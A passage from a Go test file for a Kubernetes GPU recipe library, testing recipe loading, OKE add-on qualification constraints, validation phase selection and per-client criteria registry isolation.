			t.Fatalf("iteration %d: NewClientContext succeeded, want the invalid allowlist rejected", i)
		}
	}
	if delta := recipe.CachedStoreCountForTesting() - baselineStore; delta != 0 {
		t.Errorf("storeCache grew by %d after 3 failed constructions; want 0", delta)
	}
	if delta := recipe.CachedRegistryCountForTesting() - baselineRegistry; delta != 0 {
		t.Errorf("registryCache grew by %d after 3 failed constructions; want 0", delta)
	}
}

// leafOverlayYAML is a minimal leaf RecipeMetadata overlay (carries
// spec.criteria) that LoadRecipe can auto-hydrate against the embedded
// recipe data. It targets the h100-eks-training chain (no OS pin) so the
// hydrated result's only top-level readiness constraint is
// K8s.server.version — keeping the ValidateState assertion below
// decoupled from OS-mixin constraints while still exercising real
// embedded resolution (base + h100-any + eks + eks-training).
const leafOverlayYAML = `kind: RecipeMetadata
apiVersion: aicr.run/v1beta1
metadata:
  name: aicr-loadrecipe-test
spec:
  base: h100-eks-training
  criteria:
    service: eks
    accelerator: h100
    intent: training
  componentRefs: []
`

// TestLoadRecipe_HydratesAndOwns proves LoadRecipe loads a leaf overlay
// file through the Client's provider, hydrates it against the embedded
// recipe data (Components populated), stamps the producing Client as
// owner, and produces a RecipeResult that ValidateState accepts (the
// owner/internal wiring is correct end-to-end).
func TestLoadRecipe_HydratesAndOwns(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	overlayPath := filepath.Join(dir, "overlay.yaml")
	if err := os.WriteFile(overlayPath, []byte(leafOverlayYAML), 0o600); err != nil {
		t.Fatalf("setup: write overlay: %v", err)
	}

	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })

	result, err := client.LoadRecipe(t.Context(), overlayPath, "")
	if err != nil {
		t.Fatalf("LoadRecipe: %v", err)
	}
	if result == nil {
		t.Fatal("LoadRecipe returned nil result")
	}
	if len(result.Components) == 0 {
		t.Errorf("expected hydrated recipe to carry components, got none")
	}

	// The loaded result must be usable by ValidateState (owner-stamped,
	// internal populated). no-cluster mode keeps the run hermetic, but
	// the readiness pre-flight still evaluates the recipe's resolution
	// constraints (e.g., K8s.server.version >= 1.33) against the
	// snapshot — so supply a snapshot that satisfies them.
	phases, err := client.ValidateState(t.Context(), result, k8sVersionSnapshot(),
		aicr.WithValidationNoCluster(true))
	if err != nil {
		t.Fatalf("ValidateState on loaded recipe: %v", err)
	}
	if len(phases) == 0 {
		t.Errorf("expected at least one phase result from no-cluster validation, got none")
	}
}

// TestLoadRecipe_BareResultNoCriteria proves LoadRecipe accepts an
// already-hydrated RecipeResult file that carries no spec.criteria — the
// same tolerance recipe.LoadFromFile has historically had. The resolve
// path rejects a nil Criteria as a builder bug, but a file loaded from
// disk legitimately may omit it; LoadRecipe must not diverge from the CLI
// loader's behavior or the validate-command kind-handling tests break.
func TestLoadRecipe_BareResultNoCriteria(t *testing.T) {
	t.Parallel()

	const bareResult = `kind: RecipeResult
apiVersion: aicr.run/v1
metadata:
  version: test
componentRefs: []
`
	dir := t.TempDir()
	recipePath := filepath.Join(dir, "recipe.yaml")
	if err := os.WriteFile(recipePath, []byte(bareResult), 0o600); err != nil {
		t.Fatalf("setup: write recipe: %v", err)
	}

	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })

	result, err := client.LoadRecipe(t.Context(), recipePath, "")
	if err != nil {
		t.Fatalf("LoadRecipe on bare RecipeResult: %v", err)
	}
	if result == nil {
		t.Fatal("LoadRecipe returned nil result")
	}
	// With no criteria the facade Name is empty, but Resolved() must still be
	// populated so downstream validate/evidence paths work.
	if result.Name != "" {
		t.Errorf("Name = %q, want empty for a criteria-less recipe", result.Name)
	}
	if result.Resolved() == nil {
		t.Error("Resolved() = nil, want the loaded recipe")
	}
}

// TestResolveRecipeFromSnapshot_OKEGpuStackQualification proves the OKE
// gpuStack profile qualifies fail-closed end to end against a snapshot: the
// add-on projection is the canonical signal for both values, and the legacy
// device-plugin tripwire (in-cluster reading) additionally guards
// operator-managed — a legacy cluster (add-on absent, legacy DaemonSet
// active) can qualify NEITHER value, and a snapshot missing either reading
// fails with "reading … is unavailable" rather than passing open.
func TestResolveRecipeFromSnapshot_OKEGpuStackQualification(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		profile string
		snap    *aicr.Snapshot
		wantErr string // "" => resolution succeeds
	}{
		{
			name:    "add-on installed qualifies the default oci-managed",
			profile: "",
			snap:    okeQualificationSnapshot("installed", "none"),
		},
		{
			name:    "add-on installed fails operator-managed closed",
			profile: "gpuStack=operator-managed",
			snap:    okeQualificationSnapshot("installed", "active"),
			wantErr: `constraint "K8s.oke-addons.nvidia-gpu-plugin" failed`,
		},
		{
			name:    "add-on absent with no legacy plugin qualifies operator-managed",
			profile: "gpuStack=operator-managed",
			snap:    okeQualificationSnapshot("absent", "none"),
		},
		{
			name:    "add-on absent fails the default oci-managed closed",
			profile: "",
			snap:    okeQualificationSnapshot("absent", "none"),
			wantErr: `constraint "K8s.oke-addons.nvidia-gpu-plugin" failed`,
		},
		{
			name:    "non-ACTIVE lifecycle marker fails oci-managed closed",
			profile: "",
			snap:    okeQualificationSnapshot("addon-deleting", "none"),
			wantErr: `constraint "K8s.oke-addons.nvidia-gpu-plugin" failed`,
		},
		{
			name:    "non-ACTIVE lifecycle marker fails operator-managed closed",
			profile: "gpuStack=operator-managed",
			snap:    okeQualificationSnapshot("addon-deleting", "none"),
			wantErr: `constraint "K8s.oke-addons.nvidia-gpu-plugin" failed`,
		},
		{
			name:    "legacy plugin active trips operator-managed (double-advertisement guard)",
			profile: "gpuStack=operator-managed",
			snap:    okeQualificationSnapshot("absent", "active"),
			wantErr: `constraint "K8s.oke-legacy-plugin.nvidia-gpu-device-plugin" failed`,
		},
		{
			name:    "legacy plugin unknown (clientless snapshot) fails operator-managed closed",
			profile: "gpuStack=operator-managed",
			snap:    okeQualificationSnapshot("absent", "unknown"),
			wantErr: `constraint "K8s.oke-legacy-plugin.nvidia-gpu-device-plugin" failed`,
		},
		{
			name:    "legacy plugin active does not gate oci-managed (the add-on manages the same DaemonSet)",
			profile: "",
			snap:    okeQualificationSnapshot("installed", "active"),
		},
		{
			name:    "snapshot without the add-on projection fails closed (reading unavailable)",
			profile: "",
			snap:    okeQualificationSnapshot("", "none"),
			wantErr: "l40s-oke-training K8s.oke-addons.nvidia-network-operator (requires absent, snapshot has no value)",
		},
		{
			name:    "snapshot without the legacy-plugin reading fails operator-managed closed",
			profile: "gpuStack=operator-managed",
			snap:    okeQualificationSnapshot("absent", ""),
			wantErr: `reading "K8s.oke-legacy-plugin.nvidia-gpu-device-plugin" is unavailable`,
		},
		{
			name:    "add-on on the envvar strategy fails oci-managed (the hardened toolkit refuses envvar grants)",
			profile: "",
			snap:    okeAddonsSnapshotWithStrategy("installed", "absent", "none", "envvar"),
			wantErr: `constraint "K8s.oke-gpu-plugin.device-list-strategy" failed`,
		},
		{
			name:    "snapshot without the strategy reading fails oci-managed closed",
			profile: "",
			snap:    okeAddonsSnapshotWithStrategy("installed", "absent", "none", ""),
			wantErr: `reading "K8s.oke-gpu-plugin.device-list-strategy" is unavailable`,
		},
		{
			name:    "the add-on strategy does not gate operator-managed (no add-on there)",
			profile: "gpuStack=operator-managed",
			snap:    okeAddonsSnapshotWithStrategy("absent", "absent", "none", "absent"),
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
			if err != nil {
				t.Fatalf("NewClient: %v", err)
			}
			t.Cleanup(func() { _ = c.Close() })

			crit, err := recipe.BuildCriteriaWithRegistry(nil,
				recipe.WithServiceRegistry("oke"),
				recipe.WithAcceleratorRegistry("l40s"),
				recipe.WithIntentRegistry("training"),
				recipe.WithOSRegistry("ol"),
			)
			if err != nil {
				t.Fatalf("BuildCriteria: %v", err)
			}

			_, err = c.ResolveRecipeFromSnapshotWithProfile(t.Context(), aicr.WrapCriteria(crit), tt.snap, tt.profile)
			if tt.wantErr != "" {
				if err == nil || !strings.Contains(err.Error(), tt.wantErr) {
					t.Fatalf("ResolveRecipeFromSnapshotWithProfile error = %v, want containing %q", err, tt.wantErr)
				}
				return
			}
			if err != nil {
				t.Fatalf("ResolveRecipeFromSnapshotWithProfile: %v", err)
			}
		})
	}
}

// TestResolveRecipeFromSnapshot_OKENetworkOperatorAddonGate checks that
// resolving an OKE leaf that deploys network-operator fails, naming the
// constraint, unless the snapshot reads the NvidiaNetworkOperator add-on as
// absent.
func TestResolveRecipeFromSnapshot_OKENetworkOperatorAddonGate(t *testing.T) {
	t.Parallel()

	const gate = "K8s.oke-addons.nvidia-network-operator"
	tests := []struct {
		name        string
		accelerator string
		os          string
		platform    string
		nnoState    string // NNO is the NVIDIA Network Operator add-on.
		wantErr     string // "" => resolution succeeds
	}{
		{name: "l40s add-on absent qualifies", accelerator: "l40s", os: "ol", nnoState: "absent"},
		{name: "l40s kubeflow add-on absent qualifies", accelerator: "l40s", os: "ol", platform: "kubeflow", nnoState: "absent"},
		{name: "gb200 add-on absent qualifies", accelerator: "gb200", os: "ol", nnoState: "absent"},
		{
			name:        "l40s add-on installed fails closed",
			accelerator: "l40s",
			os:          "ol",
			nnoState:    "installed",
			wantErr:     "l40s-oke-training " + gate + " (requires absent, snapshot has installed)",
		},
		{
			name:        "gb200 add-on installed fails closed",
			accelerator: "gb200",
			os:          "ol",
			nnoState:    "installed",
			wantErr:     "gb200-oke-training " + gate + " (requires absent, snapshot has installed)",
		},
		{
			name:        "l40s kubeflow add-on installed fails closed",
			accelerator: "l40s",
			os:          "ol",
			platform:    "kubeflow",
			nnoState:    "installed",
			wantErr:     "l40s-oke-training-kubeflow " + gate + " (requires absent, snapshot has installed)",
		},
		{
			name:        "gb200 ubuntu add-on installed fails closed",
			accelerator: "gb200",
			os:          "ubuntu",
			nnoState:    "installed",
			wantErr:     "gb200-oke-ubuntu-training " + gate + " (requires absent, snapshot has installed)",
		},
		{
			name:        "gb200 ubuntu kubeflow add-on installed fails closed",
			accelerator: "gb200",
			os:          "ubuntu",
			platform:    "kubeflow",
			nnoState:    "installed",
			wantErr:     "gb200-oke-ubuntu-training-kubeflow " + gate + " (requires absent, snapshot has installed)",
		},
		{
			name:        "gb300 ubuntu add-on installed fails closed",
			accelerator: "gb300",
			os:          "ubuntu",
			nnoState:    "installed",
			wantErr:     "gb300-oke-ubuntu-training " + gate + " (requires absent, snapshot has installed)",
		},
		{
			name:        "add-on mid-create fails closed",
			accelerator: "l40s",
			os:          "ol",
			nnoState:    "addon-creating",
			wantErr:     "l40s-oke-training " + gate + " (requires absent, snapshot has addon-creating)",
		},
		{
			name:        "missing reading fails closed",
			accelerator: "gb200",
			os:          "ol",
			nnoState:    "",
			wantErr:     "gb200-oke-training " + gate,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
			if err != nil {
				t.Fatalf("NewClient: %v", err)
			}
			t.Cleanup(func() { _ = c.Close() })

			opts := []recipe.RegistryCriteriaOption{
				recipe.WithServiceRegistry("oke"),
				recipe.WithAcceleratorRegistry(tt.accelerator),
				recipe.WithIntentRegistry("training"),
				recipe.WithOSRegistry(tt.os),
			}
			if tt.platform != "" {
				opts = append(opts, recipe.WithPlatformRegistry(tt.platform))
			}
			crit, err := recipe.BuildCriteriaWithRegistry(nil, opts...)
			if err != nil {
				t.Fatalf("BuildCriteria: %v", err)
			}

			snap := okeAddonsSnapshot("installed", tt.nnoState, "none")
			_, err = c.ResolveRecipeFromSnapshotWithProfile(t.Context(), aicr.WrapCriteria(crit), snap, "")
			if tt.wantErr != "" {
				if err == nil || !strings.Contains(err.Error(), tt.wantErr) {
					t.Fatalf("ResolveRecipeFromSnapshotWithProfile error = %v, want containing %q", err, tt.wantErr)
				}
				return
			}
			if err != nil {
				t.Fatalf("ResolveRecipeFromSnapshotWithProfile: %v", err)
			}
		})
	}
}

// okeQualificationSnapshot returns okeAddonsSnapshot with the
// NvidiaNetworkOperator add-on absent.
func okeQualificationSnapshot(addonState, legacyState string) *aicr.Snapshot {
	return okeAddonsSnapshot(addonState, "absent", legacyState)
}

// okeAddonsSnapshot returns okeAddonsSnapshotWithStrategy with the add-on on
// the volume-mounts device-list strategy that oci-managed requires.
func okeAddonsSnapshot(addonState, nnoState, legacyState string) *aicr.Snapshot {
	return okeAddonsSnapshotWithStrategy(addonState, nnoState, legacyState, "volume-mounts")
}

// okeAddonsSnapshotWithStrategy returns an OKE Snapshot at Kubernetes v1.34.0
// with the given NvidiaGpuPlugin, NvidiaNetworkOperator (NNO), legacy
// device-plugin and add-on device-list strategy readings. Constraints on an
// omitted reading fail as unavailable. Special cases are:
//
//   - An empty addonState omits the oke-addons subtype, including nnoState.
//   - An empty nnoState omits only the nvidia-network-operator key.
//   - An empty legacyState omits the oke-legacy-plugin subtype.
//   - An empty strategy omits the oke-gpu-plugin subtype.
func okeAddonsSnapshotWithStrategy(addonState, nnoState, legacyState, strategy string) *aicr.Snapshot {
	k8s := measurement.NewMeasurement(measurement.TypeK8s).
		WithSubtypeBuilder(
			measurement.NewSubtypeBuilder("server").
				SetString(measurement.KeyVersion, "v1.34.0"),
		)
	if addonState != "" {
		addons := measurement.NewSubtypeBuilder("oke-addons").
			SetString("nvidia-gpu-plugin", addonState)
		if nnoState != "" {
			addons = addons.SetString("nvidia-network-operator", nnoState)
		}
		k8s = k8s.WithSubtypeBuilder(addons)
	}
	if legacyState != "" {
		k8s = k8s.WithSubtypeBuilder(
			measurement.NewSubtypeBuilder("oke-legacy-plugin").
				SetString("nvidia-gpu-device-plugin", legacyState),
		)
	}
	if strategy != "" {
		k8s = k8s.WithSubtypeBuilder(
			measurement.NewSubtypeBuilder("oke-gpu-plugin").
				SetString("device-list-strategy", strategy),
		)
	}
	return aicr.WrapSnapshot(&snapshotter.Snapshot{
		Measurements: []*measurement.Measurement{k8s.Build()},
	})
}

// k8sVersionSnapshot builds a minimal Snapshot whose K8s/server/version
// reading satisfies the readiness constraints carried by the embedded
// h100-eks-training chain (the strictest is ">= 1.33").
func k8sVersionSnapshot() *aicr.Snapshot {
	// v1.34.0 clears the strictest readiness constraint on the
	// h100-eks-training chain (">= 1.33"). All current callers want a
	// satisfying version, so it is a fixed constant here rather than a
	// parameter (unparam would flag a param that never varies).
	const version = "v1.34.0"
	return aicr.WrapSnapshot(&snapshotter.Snapshot{
		Measurements: []*measurement.Measurement{
			measurement.NewMeasurement(measurement.TypeK8s).
				WithSubtypeBuilder(
					measurement.NewSubtypeBuilder("server").
						SetString("version", version),
				).
				Build(),
		},
	})
}

// gpuHardwareSnapshot builds a Snapshot that satisfies the same K8s
// readiness constraint as k8sVersionSnapshot and additionally carries a
// GPU/hardware subtype with driver-loaded set to the given value.
// Used to drive the snapshot-based auto-detection of the GPU Operator's
// driver.enabled Helm value (see gpu_driver_state.go).
// gpuHardwareSnapshot builds the coherent cases: a preinstalled driver
// means Install-mode pools, an unloaded driver means None-mode pools. Use
// gpuHardwareSnapshotPools directly to decouple pool mode from the sampled
// driver state (e.g. Install pools mid-reimage with no driver loaded).
func gpuHardwareSnapshot(driverLoaded bool) *aicr.Snapshot {
	return gpuHardwareSnapshotPools(
		map[bool]string{true: "Install", false: "None"}[driverLoaded], driverLoaded)
}

func gpuHardwareSnapshotPools(poolMode string, driverLoaded bool) *aicr.Snapshot {
	const version = "v1.34.0"
	return aicr.WrapSnapshot(&snapshotter.Snapshot{
		Measurements: []*measurement.Measurement{
			measurement.NewMeasurement(measurement.TypeK8s).
				WithSubtypeBuilder(
					measurement.NewSubtypeBuilder("server").
						SetString("version", version),
				).
				// k8s.node.provider is the fingerprint source of truth for
				// service (pkg/fingerprint.FromMeasurements), which
				// NodeTopology.gpu-nodes.label reads to select its
				// pre-deployment universe label per service (#2359). Real
				// collector snapshots always include it; only the historical
				// test fixtures didn't. Kept alongside "aks-gpu-pools" because
				// both are AKS-shaped fixtures that also cover GKE flows.
				WithSubtypeBuilder(
					measurement.NewSubtypeBuilder("node").
						SetString("provider", "gke"),
				).
				// The AKS gpuProfile.driver projection the pool-mode
				// collector emits (Install = AKS preinstall, None =
				// --gpu-driver none).
				WithSubtypeBuilder(
					measurement.NewSubtypeBuilder("aks-gpu-pools").
						SetString("gpu-driver", poolMode),
				).
				Build(),
			measurement.NewMeasurement(measurement.TypeGPU).
				WithSubtypeBuilder(
					measurement.NewSubtypeBuilder("hardware").
						SetBool("gpu-present", true).
						SetInt("gpu-count", 8).
						SetBool("driver-loaded", driverLoaded),
				).
				Build(),
			// Node-topology label readings in the collector's
			// "<value>|<nodes>" encoding: the GKE gpuStack gke-default
			// default quantifies its negated opt-out-label constraint over
			// the GPU-node set (nodes carrying
			// cloud.google.com/gke-accelerator — label absent everywhere,
			// the default GKE cluster shape), and a snapshot without the
			// readings fails GKE resolution closed.
			measurement.NewMeasurement(measurement.TypeNodeTopology).
				WithSubtypeBuilder(
					measurement.NewSubtypeBuilder("label").
						SetString("cloud.google.com/gke-accelerator", "nvidia-h100-80gb|gpu-a"),
				).
				Build(),
		},
	})
}

// loadTestRecipe constructs an EmbeddedSource Client and loads the
// shared leaf overlay through it, returning both so callers can drive
// ValidateState. The Client is registered for cleanup on t.
func loadTestRecipe(t *testing.T) (*aicr.Client, *aicr.RecipeResult) {
	t.Helper()
	dir := t.TempDir()
	overlayPath := filepath.Join(dir, "overlay.yaml")
	if err := os.WriteFile(overlayPath, []byte(leafOverlayYAML), 0o600); err != nil {
		t.Fatalf("setup: write overlay: %v", err)
	}
	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })
	result, err := client.LoadRecipe(t.Context(), overlayPath, "")
	if err != nil {
		t.Fatalf("LoadRecipe: %v", err)
	}
	return client, result
}

// TestValidateState_PhaseSelection proves WithValidationPhases restricts
// the run to exactly the requested phase(s), in order. Run in no-cluster
// mode so no Kubernetes resources are created; the per-Client provider
// (EmbeddedSource) loads the validator catalog so the run reaches the
// phase loop rather than failing catalog load.
func TestValidateState_PhaseSelection(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name   string
		phases []aicr.Phase
		want   []aicr.Phase
	}{
		{
			name:   "single deployment phase",
			phases: []aicr.Phase{aicr.PhaseDeployment},
			want:   []aicr.Phase{aicr.PhaseDeployment},
		},
		{
			name:   "deployment then conformance",
			phases: []aicr.Phase{aicr.PhaseDeployment, aicr.PhaseConformance},
			want:   []aicr.Phase{aicr.PhaseDeployment, aicr.PhaseConformance},
		},
		{
			name:   "unset runs all phases",
			phases: nil,
			want:   []aicr.Phase{aicr.PhaseDeployment, aicr.PhaseConformance, aicr.PhasePerformance},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			client, result := loadTestRecipe(t)

			opts := []aicr.ValidateOption{aicr.WithValidationNoCluster(true)}
			if tt.phases != nil {
				opts = append(opts, aicr.WithValidationPhases(tt.phases...))
			}

			phases, err := client.ValidateState(t.Context(), result,
				k8sVersionSnapshot(), opts...)
			if err != nil {
				t.Fatalf("ValidateState: %v", err)
			}

			got := make([]aicr.Phase, 0, len(phases))
			for _, pr := range phases {
				got = append(got, pr.Phase)
			}
			if len(got) != len(tt.want) {
				t.Fatalf("phase count = %d (%v), want %d (%v)", len(got), got, len(tt.want), tt.want)
			}
			for i := range tt.want {
				if got[i] != tt.want[i] {
					t.Errorf("phase[%d] = %q, want %q (full: %v)", i, got[i], tt.want[i], got)
				}
			}
		})
	}
}

// TestValidateState_RejectsInvalidPhase proves an unrecognized phase value
// passed via WithValidationPhases is rejected with ErrCodeInvalidRequest
// before any cluster work — a typed Phase typo must not silently degrade to
// an empty/skipped run. Run in no-cluster mode so the only thing under test
// is the phase guard.
func TestValidateState_RejectsInvalidPhase(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name   string
		phases []aicr.Phase
	}{
		{name: "typo", phases: []aicr.Phase{aicr.Phase("deploymnt")}},
		{name: "empty string", phases: []aicr.Phase{aicr.Phase("")}},
		{name: "wildcard not accepted by facade", phases: []aicr.Phase{aicr.Phase("all")}},
		{name: "valid then invalid", phases: []aicr.Phase{aicr.PhaseDeployment, aicr.Phase("bogus")}},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			client, result := loadTestRecipe(t)

			_, err := client.ValidateState(t.Context(), result,
				k8sVersionSnapshot(),
				aicr.WithValidationNoCluster(true),
				aicr.WithValidationPhases(tt.phases...))
			if err == nil {
				t.Fatal("expected error for invalid phase, got nil")
			}
			var se *aicrerrors.StructuredError
			if !errors.As(err, &se) || se.Code != aicrerrors.ErrCodeInvalidRequest {
				t.Errorf("expected ErrCodeInvalidRequest, got %v", err)
			}
		})
	}
}

// TestValidateState_ScalePhase proves the explicit scale phase is accepted by
// the facade, must be requested alone, and fails closed when the recipe has
// not opted in. The test recipe declares no validation.scale.checks.
func TestValidateState_ScalePhase(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		phases  []aicr.Phase
		wantMsg string
	}{
		{name: "alone without an opt-in", phases: []aicr.Phase{aicr.PhaseScale}, wantMsg: "declares no validation.scale.checks"},
		{name: "combined with another phase", phases: []aicr.Phase{aicr.PhaseScale, aicr.PhaseDeployment}, wantMsg: "cannot be combined"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			client, result := loadTestRecipe(t)
			_, err := client.ValidateState(t.Context(), result,
				k8sVersionSnapshot(),
				aicr.WithValidationNoCluster(true),
				aicr.WithValidationPhases(tt.phases...))
			errorstest.WantError(t, err, aicrerrors.ErrCodeInvalidRequest, tt.wantMsg)
		})
	}

	t.Run("invalid phase message lists scale", func(t *testing.T) {
		t.Parallel()

		client, result := loadTestRecipe(t)
		_, err := client.ValidateState(t.Context(), result, k8sVersionSnapshot(),
			aicr.WithValidationNoCluster(true), aicr.WithValidationPhases(aicr.Phase("bogus")))
		errorstest.WantError(t, err, aicrerrors.ErrCodeInvalidRequest, "scale")
	})
}

// TestRecipeResult_Resolved proves Resolved() exposes the full underlying
// recipe.RecipeResult after LoadRecipe — including the resolution
// constraints and validation config the lossy facade shape omits — so
// internal consumers (phase warnings, evidence emission) can reach them.
func TestRecipeResult_Resolved(t *testing.T) {
	t.Parallel()

	_, result := loadTestRecipe(t)

	resolved := result.Resolved()
	if resolved == nil {
		t.Fatal("Resolved() returned nil for a LoadRecipe result")
	}
	// The full recipe carries Criteria (used to derive the facade Name)
	// and at least one resolution constraint (the h100-eks-training chain
	// pins K8s.server.version) — neither is on the facade RecipeResult.
	if resolved.Criteria == nil {
		t.Error("Resolved().Criteria = nil, want the hydrated criteria")
	}
	if len(resolved.Constraints) == 0 {
		t.Error("Resolved().Constraints is empty, want the chain's resolution constraints")
	}

	// A RecipeResult NOT produced by the Client has a nil internal and
	// Resolved() must return nil rather than panic.
	var empty aicr.RecipeResult
	if empty.Resolved() != nil {
		t.Error("Resolved() on a zero-value RecipeResult = non-nil, want nil")
	}
}

// TestValidateState_ImageAndCommitOptions proves the three new validate
// options (commit + image registry/tag overrides) translate cleanly and a
// no-cluster ValidateState run still succeeds with them set. The overrides
// only influence emitted Job images (not exercised in no-cluster mode), so
// the assertion is that the option plumbing doesn't break the run.
func TestValidateState_ImageAndCommitOptions(t *testing.T) {
	t.Parallel()

	client, result := loadTestRecipe(t)

	phases, err := client.ValidateState(t.Context(), result, k8sVersionSnapshot(),
		aicr.WithValidationNoCluster(true),
		aicr.WithValidationCommit("abc1234"),
		aicr.WithValidationImageRegistryOverride("localhost:5001"),
		aicr.WithValidationImageTagOverride("dev"),
	)
	if err != nil {
		t.Fatalf("ValidateState with image/commit options: %v", err)
	}
	if len(phases) == 0 {
		t.Error("expected at least one phase result, got none")
	}

	// Empty-string overrides are the unset sentinel and must be accepted
	// the same as omitting the option entirely.
	if _, err := client.ValidateState(t.Context(), result, k8sVersionSnapshot(),
		aicr.WithValidationNoCluster(true),
		aicr.WithValidationCommit(""),
		aicr.WithValidationImageRegistryOverride(""),
		aicr.WithValidationImageTagOverride(""),
	); err != nil {
		t.Fatalf("ValidateState with empty overrides: %v", err)
	}
}

// writeExternalCriterionData lays out a minimal --data directory that the
// layered FilesystemSource provider can load: a registry.yaml (required) plus
// an overlay declaring a non-OSS criteria value. Loading this provider's
// catalog seeds that provider's criteria registry with the external value,
// mirroring the e2e fixture in tests/chainsaw/cli/criteria-registry.
func writeExternalCriterionData(t *testing.T, service string) string {
	t.Helper()
	overlay := "apiVersion: aicr.run/v1beta1\n" +
		"kind: RecipeMetadata\n" +
		"metadata:\n  name: " + service + "-h100-training\n" +
		"spec:\n  base: base\n  criteria:\n" +
		"    service: " + service + "\n    accelerator: h100\n    intent: training\n" +
		"  componentRefs: []\n"
	return providertest.WriteDir(t, map[string][]byte{
		"registry.yaml":                         []byte(providertest.EmptyRegistryYAML),
		"overlays/" + service + "-overlay.yaml": []byte(overlay),
	})
}

// TestClient_LoadCatalogSeedsCriteriaRegistry verifies that LoadCatalog seeds
// THIS Client's per-provider criteria registry: embedded OSS values are always
// present, and a FilesystemSource --data overlay declaring a non-OSS service
// value becomes Has()-visible after LoadCatalog. A separate EmbeddedSource
// client's registry must NOT see the external value — that is the per-provider
// isolation guarantee Stage 4 relies on.
func TestClient_LoadCatalogSeedsCriteriaRegistry(t *testing.T) {
	// Not parallel: asserts on per-provider criteria-registry state seeded by
	// LoadCatalog, and uses t.Setenv (which forbids t.Parallel). Clearing
	// AICR_CRITERIA_STRICT neutralizes the CI gate (make test sets it to 1) so
	// each freshly-constructed per-provider registry starts non-strict and the
	// external --data value is admitted — strict-mode behavior is covered
	// separately in TestClient_CriteriaRegistryStrictMode.
	t.Setenv("AICR_CRITERIA_STRICT", "")

	const externalService = "ncp-internal-test"
	dataDir := writeExternalCriterionData(t, externalService)

	fsClient, err := aicr.NewClient(aicr.WithRecipeSource(aicr.FilesystemSource(dataDir)))
	if err != nil {
		t.Fatalf("NewClient(FilesystemSource): %v", err)
	}
	t.Cleanup(func() { _ = fsClient.Close() })

	embClient, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient(EmbeddedSource): %v", err)
	}
	t.Cleanup(func() { _ = embClient.Close() })

	if err := fsClient.LoadCatalog(t.Context()); err != nil {
		t.Fatalf("fsClient.LoadCatalog: %v", err)
	}
	if err := embClient.LoadCatalog(t.Context()); err != nil {
		t.Fatalf("embClient.LoadCatalog: %v", err)
	}

	fsReg := fsClient.CriteriaRegistry()
	if fsReg == nil {
		t.Fatal("fsClient.CriteriaRegistry() returned nil")
	}
	embReg := embClient.CriteriaRegistry()
	if embReg == nil {
		t.Fatal("embClient.CriteriaRegistry() returned nil")
	}

	// Embedded OSS criteria are seeded into both registries after LoadCatalog.
	if !fsReg.Has(recipe.FieldService, "eks") {
		t.Error("fsClient registry missing embedded OSS service 'eks'")
	}
	if !embReg.Has(recipe.FieldService, "eks") {
		t.Error("embClient registry missing embedded OSS service 'eks'")
	}

	// The external --data overlay's novel service value is visible ONLY in the
	// FilesystemSource client's registry — the EmbeddedSource client never
	// walked that directory, so its registry is isolated.
	if !fsReg.Has(recipe.FieldService, externalService) {
		t.Errorf("fsClient registry missing external service %q after LoadCatalog", externalService)
	}
	if embReg.Has(recipe.FieldService, externalService) {
		t.Errorf("embClient registry leaked external service %q (per-provider isolation broken)", externalService)
	}
}

// TestClient_CriteriaRegistryStrictMode verifies that SetStrict applied to the
// Client's own registry hides external-origin values while keeping embedded
// OSS values — the per-Client equivalent of the --criteria-strict gate.
func TestClient_CriteriaRegistryStrictMode(t *testing.T) {
	// Not parallel: mutates per-provider registry strict state and uses
	// t.Setenv (which forbids t.Parallel). Clear AICR_CRITERIA_STRICT so the
	// registry starts non-strict regardless of the CI gate (make test sets it
	// to 1); the test then flips strict explicitly via SetStrict.
	t.Setenv("AICR_CRITERIA_STRICT", "")

	const externalService = "ncp-strict-test"
	dataDir := writeExternalCriterionData(t, externalService)

	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.FilesystemSource(dataDir)))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })

	if err := client.LoadCatalog(t.Context()); err != nil {
		t.Fatalf("LoadCatalog: %v", err)
	}

	reg := client.CriteriaRegistry()
	if !reg.Has(recipe.FieldService, externalService) {
		t.Fatalf("precondition: external service %q not seeded", externalService)
	}

	reg.SetStrict(true)
	t.Cleanup(func() { reg.SetStrict(false) })

	if reg.Has(recipe.FieldService, externalService) {
		t.Errorf("strict mode must hide external service %q", externalService)
	}
	if !reg.Has(recipe.FieldService, "eks") {
		t.Error("strict mode must still admit embedded OSS service 'eks'")
	}
}

// TestClient_LoadCatalogGuards verifies the nil-context and closed-Client
// rejections on LoadCatalog match the other Client methods.
func TestClient_LoadCatalogGuards(t *testing.T) {
	t.Parallel()

	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}

	//nolint:staticcheck // intentional nil-context guard test
	if err := client.LoadCatalog(nil); err == nil {
		t.Error("LoadCatalog(nil ctx) must be rejected")
	}

	if err := client.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
